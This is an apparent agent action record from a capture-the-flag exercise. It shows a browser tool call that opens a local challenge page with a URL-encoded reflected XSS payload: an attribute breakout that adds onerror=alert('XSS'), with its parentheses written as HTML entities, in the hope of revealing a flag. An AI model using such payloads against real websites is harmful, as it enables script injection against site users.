# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~10s, onerror fires on img with invalid src unlike autofocus which doesn't work on img; expect alert to actually execute and potentially reveal flag","directly_call_identifier":"xss_onerror_verify_execution","directly_call_tool_name":"use_browser","directly_call_tool_params":{"headless":"no","op":"open","session":"ai-browser","timeout":30,"url":"http://127.0.0.1:32822/page?name=x%22%20onerror%3Dalert%26%2340%3B%27XSS%27%26%2341%3B%20%22"}}
```

